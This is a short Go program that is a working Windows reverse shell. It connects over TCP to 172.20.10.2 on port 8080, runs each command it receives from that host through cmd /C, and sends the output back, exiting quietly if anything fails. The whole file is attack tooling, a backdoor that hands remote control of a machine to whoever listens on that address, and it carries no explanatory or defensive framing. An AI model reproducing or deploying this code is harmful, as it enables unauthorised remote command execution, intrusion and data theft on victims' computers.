package main

import (
	"bufio"
	"net"
	"os"
	"os/exec"
)

func main() {
	const IP string = "172.20.10.2"
	const PORT string = "8080"

	conn, err := net.Dial("tcp", IP+":"+PORT)
	if err != nil {
		os.Exit(0)
	}
	defer conn.Close()
	for {
		resp, err := bufio.NewReader(conn).ReadString('\n')
		if err != nil {
			os.Exit(0)
		}
		if string(resp) == "exit\n" {
			break

		} else {
			command, err := exec.Command("cmd", "/C", string(resp)).CombinedOutput()
			if err != nil {
				continue
			}
			_, err = conn.Write([]byte(command))
			if err != nil {
				os.Exit(0)
			}

		}

	}
}
